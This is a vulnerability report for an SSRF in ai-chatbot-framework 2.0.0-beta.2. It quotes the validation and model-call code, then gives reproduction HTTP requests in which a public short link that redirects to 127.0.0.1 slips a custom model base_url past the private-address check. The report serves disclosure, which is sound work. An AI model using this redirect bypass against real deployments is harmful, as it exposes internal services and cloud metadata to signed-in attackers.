# AI Chatbot Framework custom model base_url redirect SSRF

## Vulnerability Introduction

The `/api/settings/providers/{provider}` interface of ai-chatbot-framework 2.0.0-beta.2 allows any signed-in member to set a custom model `base_url`. The server only validates that the initial URL is a public address, while the LangChain/OpenAI SDK follows HTTP redirects by itself without re-validating the redirect target. An attacker can use a public redirect link to make the app's own process reach private / cloud metadata addresses (SSRF).

**CWE:** CWE-918 · **CVSS 3.1:** 7.7 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N`) · **Affected version:** ai-chatbot-framework 2.0.0-beta.2 · **Repository:** https://github.com/alfredfrancis/ai-chatbot-framework

## vulnerability analysis

**Entry file：** `backend/acf/api/routes.py:820-840` (`put_provider`)

![routes.py 835-840 — put_provider receives base_url → netguard.check_url → stores it](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-214226.png)

```python
if base_url and base_url != conn["base_url"] and not models.uses_server_key(provider, base_url):
    try:
        netguard.check_url(base_url)  # reached from this process: public addresses only
    except netguard.AddressError as e:
        raise HTTPException(400, str(e)) from None
conn["base_url"] = base_url
```

**Validation function：** `backend/acf/netguard.py:128-146` — `check_url()` / `check_url_async()` only validates the host of the given URL and does not inspect redirect targets.

![netguard.py 128-146 — check_url/check_url_async only validates the initial host](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-214428.png)

**Sink file：** `backend/acf/llm.py:224-226` — before a model call, `cfg.base_url` is checked only once with `check_url_async`.

![llm.py 224-226 — only checked once before the call](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-214330.png)

```python
if cfg.own_address and cfg.base_url:
    try:
        await netguard.check_url_async(cfg.base_url)
```

Then `backend/acf/llm.py:158-159` passes the user-supplied `base_url` straight to the SDK, and `llm.py:179` builds the model client:

![llm.py 158-159 — base_url passed to the SDK (init_chat_model)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-214346.png)

```python
if cfg.base_url:
    kwargs["base_url"] = cfg.base_url
...
return init_chat_model(cfg.model, model_provider=provider, **kwargs)
```

The request is finally sent by the OpenAI SDK (httpx), which enables redirect following by default (`follow_redirects=True`); the redirected address is never re-checked by `netguard`.

## Vulnerability reproduction

### data packet (internal address: blocked)

```http
PUT /api/settings/providers/openai HTTP/1.1
Host: 192.168.0.106:5175
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36
Content-Type: application/json
Accept: */*
Origin: http://192.168.0.106:5175
Cookie: acf_session=<session>

{"base_url":"http://127.0.0.1:8899/v1","api_key":null}
```

Response 400:

```json
{"detail":"127.0.0.1 is on a private network, which connections from this server can't reach. An administrator can allow it with ACF_ALLOW_PRIVATE_HOSTS."}
```

![PUT base_url=http://127.0.0.1:8899/v1 → 400 private network](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-212438.png)

### data packet (public redirect link: bypass)

```http
PUT /api/settings/providers/openai HTTP/1.1
Host: 192.168.0.106:5175
Content-Type: application/json
Cookie: acf_session=<session>

{"base_url":"https://tinyurl.com/2d2ujmgl","api_key":null}
```

Response 200 OK (`tinyurl.com` is a public host, so `netguard.check_url` passes).

`https://tinyurl.com/2d2ujmgl` is a public short link returning `301 Location: http://127.0.0.1:8899/v1`; the SDK request path `.../chat/completions` is carried over to the redirect target: `https://tinyurl.com/2d2ujmgl/chat/completions` → `http://127.0.0.1:8899/v1/chat/completions`.

![PUT base_url=https://tinyurl.com/2d2ujmgl → 200](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-212856.png)

After saving, send a chat message (triggers a model call). The request from the app process reaches 127.0.0.1:8899 through the 301 redirect:

```
POST https://tinyurl.com/2d2ujmgl/chat/completions
  → 301 Location: http://127.0.0.1:8899/v1/chat/completions
  → 127.0.0.1:8899 receives the request
```

![SSRF hit — POST /v1/chat/completions, User-Agent: AsyncOpenAI/Python 3.68.0](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-212931.png)
